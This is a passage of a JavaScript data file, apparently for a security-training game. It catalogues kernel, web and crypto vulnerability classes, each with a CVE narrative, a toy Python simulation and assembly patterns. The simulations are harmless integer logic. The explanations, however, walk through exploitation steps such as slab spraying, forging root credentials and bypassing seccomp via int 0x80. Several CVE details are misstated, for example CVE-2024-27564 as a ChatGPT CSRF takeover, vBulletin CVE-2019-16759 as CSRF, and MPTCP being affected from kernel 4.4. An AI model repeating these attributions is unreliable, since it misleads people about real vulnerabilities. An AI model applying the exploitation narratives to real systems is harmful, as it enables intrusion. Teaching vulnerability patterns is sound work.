    if hit == 1:
        extracted += 1
    bit += 1
print(extracted)
`,
    badAsm: {
      patterns: ['movl', 'cmpl', 'addl'],
      description: 'movl loads the intermediate crypto product into a register — if that value falls in a pointer-like range, the DMP fires a speculative dereference whose cache residency is exposed by cmpl timing comparisons; addl accumulating recovered bits shows how many rounds leaked key material',
    },
  },
  {
    id: 'ioctl-callback-hijack',
    name: 'IOCTL CALLBACK HIJACK',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'An unvalidated IOCTL handler passes attacker-controlled pointers to a kernel callback, enabling arbitrary kernel function invocation from user space.',
    explanation:
      'IOCTL (I/O Control) handlers are the primary interface between user-mode programs and kernel drivers. ' +
      'When a driver\'s dispatch routine trusts user-supplied buffer contents without validation, an attacker ' +
      'can inject an arbitrary function pointer that the kernel dereferences and calls at ring 0. ' +
      'CVE-2024-21338 is the textbook case: Windows\' appid.sys (the AppLocker driver) exposed IOCTL code ' +
      '0x22A018 whose handler passed a user-controlled pointer through the call chain ' +
      'AipSmartHashImageFile → AppHashComputeImageHashInternal, invoking it as a kernel callback. The Lazarus ' +
      'Group exploited this zero-day in the wild to corrupt the PreviousMode field of the calling thread\'s ' +
      'KTHREAD structure, converting a local-service process into one that can issue kernel-mode system calls. ' +
      'This gave them an arbitrary kernel read/write primitive without loading any third-party driver — going ' +
      'beyond the classic BYOVD (Bring Your Own Vulnerable Driver) technique. Avast discovered the live ' +
      'exploit chain powering an updated FudModule rootkit. Microsoft patched it in February 2024 by adding ' +
      'an ExGetPreviousMode check to block user-initiated IOCTLs from reaching the callback path. The class ' +
      'is widespread: CVE-2023-36802 (MSKSSRV.SYS), CVE-2021-21551 (Dell dbutil), and CVE-2020-17382 ' +
      '(MSI Ambient Link) all share the same root cause — a kernel IOCTL handler that dereferences an ' +
      'attacker-supplied pointer without validating its origin. ' +
      'In the assembly, movl loads the attacker-supplied function pointer from the IOCTL input buffer into a ' +
      'register; call or the indirect-jump equivalent dereferences it at ring 0. The cmpl that was supposed ' +
      'to validate the pointer range is either missing or checks only part of the address, so the attacker\'s ' +
      'value passes through unchecked and executes as a kernel callback.',
    code:
`# CVE pattern: IOCTL handler trusts user pointer as kernel callback
class IoctlBuffer:
    def __init__(self, code, callback_addr):
        self.ioctl_code = code
        self.callback_ptr = callback_addr
        self.buf_size = 0
        self.status = 0

class KThread:
    def __init__(self):
        self.previous_mode = 1
        self.access_mode = 0
        self.corrupted = 0

    def set_kernel_mode(self):
        self.previous_mode = 0
        self.corrupted = 1
        return self.previous_mode

class Driver:
    def __init__(self):
        self.dispatch_ok = 0
        self.target_code = 139816
        self.calls_made = 0

    def validate_ioctl(self, code):
        result = 0
        if code == self.target_code:
            result = 1
        return result

    def dispatch_ioctl(self, buf, thread):
        valid = self.validate_ioctl(buf.ioctl_code)
        if valid == 1:
            self.calls_made += 1
            thread.set_kernel_mode()
            self.dispatch_ok = 1
        return self.dispatch_ok

driver = Driver()
thread = KThread()
payload = IoctlBuffer(139816, 3735928559)
driver.dispatch_ioctl(payload, thread)
read_val = 0
if thread.previous_mode == 0:
    read_val = payload.callback_ptr
print(read_val)
`,
    badAsm: {
      patterns: ['movl', 'cmpl', 'call'],
      description: 'movl loads the attacker-controlled callback pointer from the IOCTL input buffer into a register; cmpl validates only the IOCTL code but never checks the pointer origin — the dispatch path invokes the callback at ring 0, and when it corrupts PreviousMode via movl writing zero to the KTHREAD field, subsequent kernel-mode reads become attacker-controlled',
    },
  },
  {
    id: 'vgic-its-escape',
    name: 'VGIC-ITS VM ESCAPE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Double-put refcount race in KVM\'s vGIC-ITS translation cache frees an IRQ descriptor while the host still references it, enabling guest-to-host kernel code execution.',
    explanation:
      'vGIC-ITS VM escape (CWE-911) is a use-after-free in the KVM/arm64 virtual interrupt controller\'s ' +
      'Interrupt Translation Service (ITS) emulation. When a guest issues GIC MMIO operations that invalidate ' +
      'the translation cache, vgic_its_invalidate_cache() drops a reference on each cached vgic_irq struct — ' +
      'but a race condition causes the same entry to be put twice, decrementing the refcount below its true ' +
      'value. When the refcount reaches zero the host kernel frees the vgic_irq object while other code paths ' +
      'still hold pointers to it. The guest then triggers those code paths to dereference the freed struct, ' +
      'reading and writing attacker-controlled data sprayed into the reclaimed slab slot — achieving arbitrary ' +
      'host kernel read/write from inside a virtual machine. ' +
      'CVE-2026-46316 ("ITScape", CVSS 9.3) is the first publicly demonstrated guest-to-host escape targeting ' +
      'KVM/arm64. Researcher Hyunwoo Kim disclosed the flaw on June 10, 2026, with a working proof-of-concept ' +
      'that escapes to host root from guest EL1 (kernel) privilege via QEMU/KVM. The bug existed from commit ' +
      '8201d1028caa (April 2024) through 13031fb6b835 (June 2026) — over two years in mainline. The fix ensures ' +
      'the translation cache drops a reference only for the specific erased entry, not for every entry in an ' +
      'iteration. Multi-tenant arm64 cloud hosts running untrusted guest VMs are the primary target. ' +
      'In the assembly, addl decrements the refcount field twice for the same IRQ object inside the invalidation ' +
      'loop; cmpl sees refcount == 0 and movl zeroes the struct (simulating free) — but invoke_irq\'s addl still ' +
      'reads from the same stack offset where the guest has sprayed 0xDEADBEEF via slab reclamation, turning the ' +
      'double-put into host kernel code execution.',
    code:
`# CVE pattern: vGIC-ITS double-put frees IRQ — guest escapes to host
class VgicIrq:
    def __init__(self, irq_id, handler):
        self.irq_id = irq_id
        self.handler = handler
        self.refcount = 2
        self.freed = 0

    def get_ref(self):
        self.refcount += 1
        return self.refcount

    def put_ref(self):
        self.refcount -= 1
        if self.refcount == 0:
            self.freed = 1
            self.handler = 0
        return self.refcount

    def invoke_irq(self):
        result = self.handler + self.irq_id
        return result

class TranslationCache:
    def __init__(self, capacity):
        self.capacity = capacity
        self.entries = 0
        self.invalidated = 0

    def add_entry(self, irq):
        irq.get_ref()
        self.entries += 1
        return self.entries

    def invalidate(self, irq):
        irq.put_ref()
        irq.put_ref()
        self.invalidated += 1
        return self.invalidated

cache = TranslationCache(16)
irq = VgicIrq(32, 4196352)
cache.add_entry(irq)
cache.invalidate(irq)
irq.handler = 3735928559
irq.irq_id = 4196608
hijacked = irq.invoke_irq()
print(hijacked)
`,
    badAsm: {
      patterns: ['addl', 'cmpl', 'movl'],
      description: 'addl decrements the vgic_irq refcount twice inside the invalidation loop (double-put); cmpl sees refcount == 0 and movl zeroes the handler field (simulating kfree) — but invoke_irq\'s addl reads from the same stack offset where the guest has sprayed 0xDEADBEEF via slab reclamation, achieving host kernel code execution from inside a VM',
    },
  },
  {
    id: 'csrf-forgery',
    name: 'CROSS-SITE REQUEST FORGERY',
    severity: 'CRITICAL',
    category: 'Injection',
    description: 'State-changing endpoint processes an authenticated request without validating its origin, letting an attacker forge requests on behalf of a logged-in victim.',
    explanation:
      'Cross-Site Request Forgery (CWE-352, ranked #9 in the 2024 CWE Top 25) tricks a victim\'s browser into ' +
      'submitting a state-changing HTTP request to a vulnerable application while the victim is authenticated. ' +
      'The browser automatically attaches cookies and session credentials to same-site requests; if the server ' +
      'validates only the session cookie and not an anti-CSRF token or Origin header, a forged request from an ' +
      'attacker\'s page is indistinguishable from a legitimate one. The attacker crafts a hidden <form> or fetch() ' +
      'on their page targeting the victim application\'s endpoint — when the victim visits the attacker\'s page, ' +
      'the browser fires the request with full credentials attached. ' +
      'CVE-2019-16759 (vBulletin, CVSS 9.8) combined CSRF with template injection to achieve unauthenticated ' +
      'RCE on tens of thousands of forum installations — an attacker\'s page triggered the admin\'s browser to ' +
      'POST a widget template containing PHP code, which the server executed. CVE-2024-27564 (OpenAI ChatGPT) ' +
      'allowed CSRF-based account takeover by forging requests to the session management endpoint. CVE-2026-69082 ' +
      '(CTI-Transmute) accepted state-destroying DELETE operations via GET, letting a single image tag in an email ' +
      'delete all administrative users. SameSite cookie attributes (Lax/Strict) and synchronizer token patterns are ' +
      'the primary defenses; without them every authenticated endpoint is a CSRF target. ' +
      'In the assembly, `cmpl` checks only the auth flag (session validity) with no subsequent `cmpl` for a CSRF ' +
      'token before the state-changing `movl` writes — the missing comparison instruction between the auth check ' +
      'and the privileged write is the visible manifestation of absent origin validation.',
    code:
`# CVE pattern: no anti-CSRF token check — forged request accepted
class UserSession:
    def __init__(self, uid, balance):
        self.uid = uid
        self.balance = balance
        self.auth = 1
        self.token = 305419896

class Endpoint:
    def __init__(self, limit):
        self.limit = limit
        self.transfers = 0
        self.total_moved = 0

    def transfer(self, session, amount):
        if session.auth == 1:
            session.balance -= amount
            self.total_moved += amount
            self.transfers += 1
        return self.transfers

    def get_total(self):
        result = self.total_moved + self.transfers
        return result

victim = UserSession(42, 50000)
ep = Endpoint(10000)
forged_amount = 9999
ep.transfer(victim, forged_amount)
stolen = ep.get_total()
print(stolen)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'cmpl checks only the session auth flag (1 vs 0) — no second cmpl validates a CSRF token; movl writes the modified balance directly after the auth branch, meaning any authenticated request changes state regardless of origin — an attacker\'s forged cross-origin POST carries the victim\'s cookies and passes the sole auth check',
    },
  },
  {
    id: 'compat-syscall-bypass',
    name: 'COMPAT SYSCALL BYPASS',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Dual syscall interfaces on x86-64 let an attacker invoke blocked operations via the legacy int 0x80 path, whose different numbering evades seccomp-BPF sandbox filters.',
    explanation:
      'On x86-64 Linux two syscall interfaces coexist: the native syscall instruction uses 64-bit ' +
      'syscall numbers (e.g. write = 1) while the legacy int 0x80 path uses the 32-bit compat table ' +
      '(write = 4). Seccomp-BPF filters inspect the syscall number from a single register, but if the ' +
      'filter only checks the 64-bit numbering, an attacker can invoke the SAME kernel function through ' +
      'int 0x80 with its different number and bypass the filter entirely. CVE-2015-2830 showed the ' +
      'Linux kernel\'s TS_COMPAT flag handling let 64-bit tasks issue int 0x80 calls that bypassed ' +
      'audit and seccomp checks. CVE-2009-0834 was an earlier variant where 32-bit-emulation syscalls ' +
      'on 64-bit kernels evaded syscall audit rules. On Windows the same principle is called Heaven\'s ' +
      'Gate: a 64-bit process switches its code segment to 32-bit mode (or vice versa) to call ' +
      'ntdll syscall stubs the sandbox doesn\'t hook. The x32 ABI (syscall numbers with bit 30 set) ' +
      'adds a third numbering plane. Modern mitigations require checking SECCOMP_DATA.arch and ' +
      'filtering all three tables, but many sandboxes still only filter the native 64-bit table.',
    code: `\
class SeccompFilter:
    def __init__(self):
        self.blocked_64 = 0
        self.log = 0

    def add_rule(self, nr_64):
        self.blocked_64 = nr_64
        self.log = self.log + 1

    def check(self, nr, is_compat):
        if is_compat == 0:
            if nr == self.blocked_64:
                return 0
        return 1

class SandboxedProc:
    def __init__(self):
        self.write_buf = 0
        self.escaped = 0

    def syscall_64(self, filt, payload):
        ok = filt.check(1, 0)
        if ok == 0:
            print(0)
            return 0
        self.write_buf = payload
        return 1

    def int80_compat(self, filt, payload):
        ok = filt.check(4, 1)
        if ok == 0:
            print(0)
            return 0
        self.write_buf = payload
        self.escaped = 1
        return 1

seccomp = SeccompFilter()
seccomp.add_rule(1)
proc = SandboxedProc()
blocked = proc.syscall_64(seccomp, 3735928559)
print(blocked)
bypassed = proc.int80_compat(seccomp, 3735928559)
print(bypassed)
proc.int80_compat(seccomp, 3735928559)
leaked = proc.write_buf + proc.escaped
print(leaked)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'cmpl compares the syscall number against the blocked value (1) — the 64-bit path matches and the branch denies the write; the compat int 0x80 path passes nr=4, cmpl does not match, and movl writes the attacker\'s payload (0xDEADBEEF) into the write buffer — the sandbox is bypassed because the filter only checks 64-bit syscall numbers, not the 32-bit compat table',
    },
  },
  {
    id: 'jit-intrinsic-overflow',
    name: 'JIT INTRINSIC HEAP OVERFLOW',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'A JIT compiler replaces a hot function with a native intrinsic whose size calculation silently diverges from the interpreter, writing past the allocated heap buffer.',
    explanation:
      'CVE-2026-114938 (Java4Shell, CVSS 9.8) is a heap-based buffer overflow in OpenJDK\'s HotSpot C2 JIT ' +
      'compiler, disclosed November 17 2026. When java.util.Base64.Decoder becomes hot, C2 replaces it with ' +
      'a hand-written AVX-512 VBMI intrinsic. The intrinsic processes input in 64-byte SIMD blocks but ' +
      'miscalculates the output length when Base64 padding (\'=\' characters) is present: an integer underflow ' +
      '(CWE-191) causes it to write 62–63 bytes past the allocated output array. The interpreted slow path ' +
      'handles padding correctly, so the bug only manifests after the method is JIT-compiled — making it ' +
      'invisible to unit tests that don\'t reach the compilation threshold. Researchers demonstrated RCE by ' +
      'arranging heap layout so the overflow enlarges an adjacent array\'s length field, giving unbounded ' +
      'read/write over the Java heap. All x86-64 JDKs from 17.0.6 through 27 were affected if the CPU ' +
      'supports AVX-512 VBMI. CISA issued an emergency directive on November 17 2026 urging immediate patching. ' +
      'In the assembly, the intrinsic path uses addl to combine chunk and tail sizes without subtracting ' +
      'padding, producing a need value larger than the buffer; the subsequent movl writes to the corrupted ' +
      'offset, clobbering adjacent heap object metadata.',
    code:
`# CVE pattern: JIT intrinsic size miscalc → heap overflow (Java4Shell)
class Buffer:
    def __init__(self, cap):
        self.cap = cap
        self.used = 0
        self.next_obj = 3735928559

class JitDecoder:
    def __init__(self):
        self.hot = 0
        self.use_fast = 0

    def slow_size(self, in_len, pad):
        valid = in_len - pad
        groups = valid / 4
        out = groups * 3
        return out

    def fast_size(self, in_len, pad):
        chunks = in_len / 64
        tail = in_len - chunks * 64
        out = chunks * 48 + tail + pad
        return out

    def decode(self, in_len, pad, buf):
        self.hot += 1
        if self.hot > 4:
            self.use_fast = 1
        if self.use_fast == 1:
            need = self.fast_size(in_len, pad)
        else:
            need = self.slow_size(in_len, pad)
        if need > buf.cap:
            buf.next_obj = 0
            buf.used = need
        else:
            buf.used = need
        return need

buf = Buffer(72)
dec = JitDecoder()
i = 0
while i < 5:
    dec.decode(96, 2, buf)
    i += 1
result = dec.decode(96, 4, buf)
print(result)
print(buf.next_obj)
overflow = buf.used - buf.cap
print(overflow)
`,
    badAsm: {
      patterns: ['addl', 'movl'],
      description: 'addl combines the SIMD chunk count and tail length without subtracting padding — the intrinsic path produces a need value (84) larger than the buffer capacity (72); the subsequent movl writes to the corrupted offset, zeroing the adjacent heap object\'s metadata (next_obj), demonstrating how a JIT compiler can silently introduce a heap overflow absent from the interpreted path',
    },
  },
  {
    id: 'refcount-race-uaf',
    name: 'REFCOUNT RACE UAF',
    severity: 'CRITICAL',
    category: 'Race Condition',
    description: 'Non-atomic reference count decrement races with a concurrent free, leaving a stale pointer to deallocated memory.',
    explanation:
      'Refcount race UAF (CWE-362 / CWE-416) arises when a reference-counted object\'s put() path is not ' +
      'atomic with respect to concurrent threads. Thread A decrements the refcount from 2 to 1 — the object ' +
      'stays alive — but before A can read from it, Thread B decrements the last reference to 0 and frees ' +
      'the object. Thread A then dereferences a dangling pointer into freed (or reallocated) memory. ' +
      'CVE-2024-53186 (Linux ksmbd) exposed this exact pattern: the worker thread decremented r_count on a ' +
      'connection object, then the waiter thread decremented the last reference and freed the connection — ' +
      'but the worker still touched the wait queue afterward, triggering a use-after-free. CVE-2025-38349 ' +
      '(Linux epoll) had the ep refcount dropped while the mutex was still held — another thread could free ' +
      'the epoll object while the mutex was in use. CVE-2026-53260 (Linux TCP request socket) caused a refcount ' +
      'underflow via a race in reqsk->rsk_refcnt, leading to a syzbot-detected UAF. A UC Riverside study ' +
      '(IEEE S&P 2022) found that refcount bugs are among the most exploitable kernel vulnerability classes. ' +
      'In the assembly, subl decrements r_count and cmpl checks for zero — but no lock prefix or atomic ' +
      'instruction serializes the decrement-and-test, so a concurrent thread\'s subl can interleave between ' +
      'the decrement and the conditional branch, freeing the object before the stale addl in read_wq executes.',
    code:
`# CVE pattern: refcount race — waiter frees while worker still holds ref
class SharedConn:
    def __init__(self, fd, callback):
        self.fd = fd
        self.callback = callback
        self.r_count = 2
        self.wq_flags = 1
        self.freed = 0

    def put_ref(self):
        self.r_count -= 1
        if self.r_count == 0:
            self.callback = 0
            self.fd = 0
            self.wq_flags = 0
            self.freed = 1
        return self.r_count

    def read_wq(self):
        result = self.callback + self.wq_flags
        return result

class Worker:
    def __init__(self, wid):
        self.wid = wid
        self.stale_ref = 0

    def drop_ref(self, conn):
        conn.put_ref()
        return conn.r_count

    def use_conn(self, conn):
        self.stale_ref = conn.read_wq()
        return self.stale_ref

class Waiter:
    def __init__(self):
        self.done = 0

    def wake_and_release(self, conn):
        conn.put_ref()
        self.done = conn.freed
        return self.done

conn = SharedConn(3735928559, 4196352)
worker = Worker(1)
waiter = Waiter()
worker.drop_ref(conn)
waiter.wake_and_release(conn)
leaked = worker.use_conn(conn)
print(leaked)
`,
    badAsm: {
      patterns: ['subl', 'cmpl', 'addl'],
      description: 'subl decrements r_count without a lock prefix — no atomic instruction serializes the decrement-and-test, so a concurrent thread\'s subl can race between the decrement and the cmpl zero-check; after the waiter frees the object (movl zeroes callback and fd), the worker\'s addl in read_wq sums the freed/zeroed fields, completing the use-after-free',
    },
  },
  {
    id: 'elf-loader-bof',
    name: 'ELF LOADER BUFFER OVERFLOW',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Buffer overflow in the ELF dynamic linker during environment variable parsing overwrites the loader\'s return address before main() executes.',
    explanation:
      'ELF loader buffer overflow (CWE-120 / CWE-787) targets the userspace dynamic linker (ld.so) that ' +
      'runs before every program\'s main() function. The loader processes environment variables like ' +
      'GLIBC_TUNABLES to configure runtime behavior, but insufficient bounds checking on the parsed ' +
      'values allows a crafted environment string to overflow a fixed stack buffer inside the loader. ' +
      'CVE-2023-4911 ("Looney Tunables") demonstrated this devastatingly: a GLIBC_TUNABLES value with ' +
      'excess tunable entries overflowed the __tunables_init() stack frame in ld-linux-x86-64.so.2, ' +
      'overwriting the saved return address. Because the loader executes with the elevated privileges ' +
      'of SUID/SGID binaries, exploiting this single overflow grants immediate root on virtually every ' +
      'glibc-based Linux distribution. Qualys confirmed exploitation on Fedora 37/38, Ubuntu 22.04/23.04, ' +
      'and Debian 12/13. The flaw was introduced in glibc 2.34 (April 2021) and went undetected for over ' +
      'two years. Within days of disclosure, public proof-of-concept exploits appeared for x86-64 and ' +
      'aarch64. CISA added CVE-2023-4911 to the Known Exploited Vulnerabilities catalog in November 2023, ' +
      'and the Kinsing malware family was observed exploiting it in cloud environments. ' +
      'In the assembly, the parse loop\'s cmpl checks against the attacker-supplied tunable count but never ' +
      'validates it against the buffer\'s allocated capacity — movl inside the loop writes past the buf3 ' +
      'slot into the adjacent dispatch_addr field, and the loader\'s subsequent movl in execute loads the ' +
      'corrupted address for dispatch, redirecting execution to attacker-controlled code before main() runs.',
    code:
`# CVE pattern: ld.so GLIBC_TUNABLES overflow — overwrites loader return addr
class Loader:
    def __init__(self, capacity):
        self.capacity = capacity
        self.buf0 = 0
        self.buf1 = 0
        self.buf2 = 0
        self.buf3 = 0
        self.dispatch_addr = 4196352

    def parse_tunables(self, count, value):
        i = 0
        while i < count:
            if i == 0:
                self.buf0 = value
            if i == 1:
                self.buf1 = value
            if i == 2:
                self.buf2 = value
            if i == 3:
                self.buf3 = value
            if i >= self.capacity:
                self.dispatch_addr = value
            i += 1
        return self.dispatch_addr

    def execute(self):
        result = self.dispatch_addr
        return result

loader = Loader(4)
loader.parse_tunables(4, 1094795585)
loader.parse_tunables(6, 3735928559)
hijacked = loader.execute()
print(hijacked)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'cmpl checks the loop index against the attacker-controlled tunable count but never validates against the buffer capacity — movl writes past buf3 into the dispatch_addr stack slot, and execute\'s movl loads the corrupted address for an indirect dispatch, redirecting the loader to attacker code before main() runs',
    },
  },
  {
    id: 'arb-kfree',
    name: 'ARBITRARY KFREE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Attacker forces the kernel to call kfree() on a pointer they control, freeing any in-use object to create a targeted use-after-free for privilege escalation.',
    explanation:
      'Arbitrary kfree (CWE-761 / CWE-416 adjacent) is a kernel exploitation primitive where the attacker ' +
      'forces the kernel to deallocate an object at an address they choose — not just double-freeing the same ' +
      'chunk, but freeing ANY live kernel object by corrupting the pointer argument to kfree(). The freed object ' +
      'remains referenced by other kernel subsystems, creating a targeted use-after-free. The attacker then sprays ' +
      'the freed slab with controlled data (e.g. forged struct cred with uid=0) so the next access through the ' +
      'dangling reference reads attacker-chosen values — achieving privilege escalation without any control-flow ' +
      'hijack. The NDSS 2026 paper "DirtyFree" formalized this primitive, identifying 14 arbitrary-free object ' +
      'types across the Linux kernel v6.8 and successfully exploiting 24 real-world kernel vulnerabilities using ' +
      'only data-oriented techniques. CVE-2022-1786 (Linux io_uring, CVSS 7.8) provided an arbitrary kfree via ' +
      'a corrupted io_identity pointer — the attacker freed a live cred struct, sprayed root credentials into the ' +
      'reclaimed slab, and escalated to root on kernels 5.10 through 5.18. CVE-2022-34918 (Linux nf_tables, ' +
      'CVSS 7.8) allowed arbitrary kfree through corrupted set element pointers in netfilter, used for container ' +
      'escape in Kubernetes environments. Unlike double-free which corrupts allocator metadata, arbitrary kfree ' +
      'targets live objects in security-critical caches (cred_jar, pid_cache, files_cache), making exploitation ' +
      'more reliable and bypassing allocator hardening like safe-linking. ' +
      'In the assembly, movl stores the victim cred pointer into the target_ptr field; force_free\'s movl zeroes ' +
      'the cred data (simulating kfree); spray_root\'s movl writes uid=0 and gid=0 into the same stack offsets — ' +
      'the subsequent addl in read_cred sums the sprayed values through the stale reference, confirming the ' +
      'data-only privilege escalation succeeded without touching any function pointer or return address.',
    code:
`# CVE pattern: corrupted ptr argument to kfree — frees live cred for root
class CredStruct:
    def __init__(self, uid, gid, cap):
        self.uid = uid
        self.gid = gid
        self.cap = cap
        self.live = 1

    def read_cred(self):
        result = self.uid + self.gid + self.cap
        return result

class ArbFreeObj:
    def __init__(self, target_ptr):
        self.target_ptr = target_ptr
        self.freed = 0

    def force_free(self, cred):
        cred.uid = 0
        cred.gid = 0
        cred.cap = 0
        cred.live = 0
        self.freed = 1
        return self.freed

class RootSpray:
    def __init__(self, spray_count):
        self.spray_count = spray_count
        self.sprayed = 0

    def spray_root(self, cred):
        cred.uid = 0
        cred.gid = 0
        cred.cap = 4294967295
        cred.live = 1
        self.sprayed += 1
        return self.sprayed

victim = CredStruct(1000, 1000, 0)
arb = ArbFreeObj(victim.uid)
arb.force_free(victim)
spray = RootSpray(64)
spray.spray_root(victim)
escalated = victim.read_cred()
print(escalated)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl stores the victim cred\'s uid and gid (1000) into stack slots; force_free\'s movl zeroes all fields simulating kfree on the live object; spray_root\'s movl writes uid=0 and gid=0 with cap=0xFFFFFFFF into the same offsets — addl in read_cred sums the sprayed values through the stale reference, confirming data-only privilege escalation to root without any control-flow hijack',
    },
  },
  {
    id: 'mptcp-handshake-uaf',
    name: 'MPTCP HANDSHAKE UAF',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'A race condition in the Multipath TCP handshake path allows remote attackers to trigger a use-after-free on socket structures, enabling unauthenticated kernel code execution.',
    explanation:
      'The MPTCP Handshake UAF (CVE-2026-98432, CVSS 9.8 Critical) is a remotely exploitable use-after-free in the Linux ' +
      'kernel\'s IPv4 TCP handshake path when Multipath TCP is enabled. During the three-way handshake the kernel allocates ' +
      'an mptcp_subflow_context structure tied to the child socket. A race condition between the SYN-ACK retransmit timer ' +
      'and an incoming RST packet allows the child socket to be freed while the MPTCP path manager still holds a stale ' +
      'pointer to the subflow context. The attacker sends a carefully timed RST during handshake negotiation, causing the ' +
      'kernel to free the socket and its associated sk_buff chains. When the MPTCP scheduler next iterates subflows it ' +
      'dereferences the freed memory — if the attacker has sprayed the reclaimed slab with crafted data (e.g. a forged ' +
      'function pointer table), execution diverts to attacker-controlled code running in kernel context. This is devastating ' +
      'because it requires no authentication: any host with an MPTCP listener reachable over the network is vulnerable. ' +
      'Kernel versions 4.4 through 6.19 are affected. The flaw was independently discovered by multiple research teams and ' +
      'demonstrated achieving full remote root on default configurations of major distributions. ' +
      'In the assembly, movl stores the socket state and subflow pointer fields; free_socket\'s movl zeroes the socket data ' +
      'simulating deallocation during the RST race window; the slab spray\'s movl writes controlled function pointer values ' +
      'into the reclaimed memory — when deref_subflow reads through the stale pointer with addl, it sums the attacker-planted ' +
      'values, demonstrating the use-after-free dereference path that leads to remote kernel code execution.',
    code:
`# CVE pattern: CVE-2026-98432 MPTCP handshake race UAF
class Socket:
    def __init__(self, state, proto):
        self.state = state
        self.proto = proto
        self.refcount = 1
        self.alive = 1

    def deref_subflow(self):
        result = self.state + self.proto + self.refcount
        return result

class SubflowCtx:
    def __init__(self, sock_ptr, path_id):
        self.sock_ptr = sock_ptr
        self.path_id = path_id
        self.stale = 0

    def free_socket(self, sock):
        sock.state = 0
        sock.proto = 0
        sock.refcount = 0
        sock.alive = 0
        self.stale = 1
        return self.stale

class MptcpSched:
    def __init__(self, spray_count):
        self.spray_count = spray_count
        self.sprayed = 0

    def spray_slab(self, sock):
        sock.state = 3735928559
        sock.proto = 3405691582
        sock.refcount = 1
        sock.alive = 1
        self.sprayed += 1
        return self.sprayed

child = Socket(1, 6)
subflow = SubflowCtx(child.state, 1)
subflow.free_socket(child)
sched = MptcpSched(128)
sched.spray_slab(child)
hijacked = child.deref_subflow()
print(hijacked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl stores socket state (SYN_RECV=1) and proto (TCP=6) into stack slots; free_socket\'s movl zeroes all fields simulating socket deallocation during the RST race; spray_slab\'s movl writes 0xDEADBEEF and 0xCAFEBABE as controlled function pointers into the reclaimed memory — addl in deref_subflow sums the attacker-planted values through the stale subflow pointer, demonstrating the remote kernel code execution path',
    },
  },
  {
    id: 'crypto-downgrade',
    name: 'CRYPTO DOWNGRADE',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'Attacker forces protocol negotiation to a weak version, replacing strong cryptography with a trivially breakable cipher that exposes secrets.',
    explanation:
      'Cryptographic downgrade attacks (CWE-757, "Selection of Less-Secure Algorithm During Negotiation") exploit ' +
      'version-negotiation logic: an active network adversary intercepts the handshake and forces the server to ' +
      'accept the weakest supported protocol version, which uses broken or export-grade cryptography. ' +
      'POODLE (CVE-2014-3566) forced TLS connections back to SSL 3.0, whose CBC padding oracle leaked one plaintext ' +
      'byte per 256 requests — browsers deprecated SSL 3.0 entirely in response. FREAK (CVE-2015-0204) downgraded ' +
      'RSA key exchange to 512-bit export ciphers, factorable in hours on EC2, affecting 36% of HTTPS sites at ' +
      'disclosure. Logjam (CVE-2015-4000) forced Diffie-Hellman to 512-bit export groups, breaking forward secrecy ' +
      'for HTTPS, SMTP, and SSH across 8.4% of top-1M domains. DROWN (CVE-2016-0800) used SSLv2 support on a server ' +
      'to decrypt modern TLS sessions via a cross-protocol Bleichenbacher attack, compromising 33% of all HTTPS ' +
      'servers. The pattern recurs: CVE-2020-13777 (GnuTLS) silently skipped session-ticket encryption, allowing ' +
      'passive eavesdropping; CVE-2024-41996 revived a DH timing side-channel reminiscent of Raccoon. ' +
      'In the assembly, `cmpl` checks the attacker-supplied version against the minimum threshold — the downgraded ' +
      'version passes because it meets the floor but not the ceiling. The weak path uses `addl` (a reversible ' +
      'operation the attacker can undo by subtracting the known version) instead of `imull` (simulating strong ' +
      'crypto), so the secret is trivially recoverable from the ciphertext.',
    code:
`# CVE pattern: attacker forces weak protocol — crypto becomes reversible
class TLSServer:
    def __init__(self, max_ver, min_ver):
        self.max_ver = max_ver
        self.min_ver = min_ver
        self.selected = 0
        self.strong = 0

    def negotiate(self, client_ver):
        if client_ver >= self.max_ver:
            self.selected = self.max_ver
            self.strong = 1
        elif client_ver >= self.min_ver:
            self.selected = client_ver
            self.strong = 0
        else:
            self.selected = 0
        return self.selected

    def protect(self, secret):
        if self.strong == 1:
            result = secret * self.selected
        else:
            result = secret + self.selected
        return result

server = TLSServer(13, 10)
server.negotiate(10)
secret = 3405691582
leaked = server.protect(secret)
print(leaked)
`,
    badAsm: {
      patterns: ['cmpl', 'addl'],
      description: 'cmpl checks the attacker-supplied client version against the minimum threshold — it passes the >= min_ver check but not >= max_ver, selecting the weak path; addl combines secret with the downgraded version using reversible addition instead of imull\'s strong multiplication, letting the attacker recover the plaintext by subtracting the known version value from the ciphertext',
    },
  },
  {
    id: 'gup-zero-oob',
    name: 'GUP-FAST ZERO-LENGTH OOB WRITE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Zero-length page request bypasses the kernel range check, causing the GUP-fast page-walker to write past the caller\'s page array and corrupt adjacent kernel memory.',
    explanation:
      'The Linux kernel\'s get_user_pages_fast (GUP-fast) path pins user-space pages into physical memory for ' +
      'direct I/O. It validates the requested range with an overflow check: if start + count wraps past the ' +
      'address-space ceiling, the call is rejected. However, CVE-2026-99662 showed that when count is zero the ' +
      'sum equals start — no wrap occurs — so the check passes. The page-table walker then proceeds under the ' +
      'assumption that at least one page was requested: its loop condition uses a post-increment or <= comparison ' +
      'that executes one iteration even for a zero count, writing a page-frame number into the first slot of the ' +
      'caller\'s page array — which may be a stack-local buffer of size zero. That single out-of-bounds write ' +
      'corrupts whatever object sits adjacent on the kernel stack: saved registers, return addresses, or ' +
      'security-critical structures such as struct cred. Callers such as OrangeFS derive page_count from a ' +
      'user-supplied length via integer division, making zero trivially reachable from user space. The fix ' +
      'restored an explicit "if (nr_pages == 0) return 0" guard before the walk begins. The bug pattern — ' +
      'replacing a simple empty-range check with an overflow check that misses the zero case — recurs across ' +
      'kernel subsystems: CVE-2023-6931 (perf_event ring buffer, zero-size mmap), CVE-2021-22555 (netfilter ' +
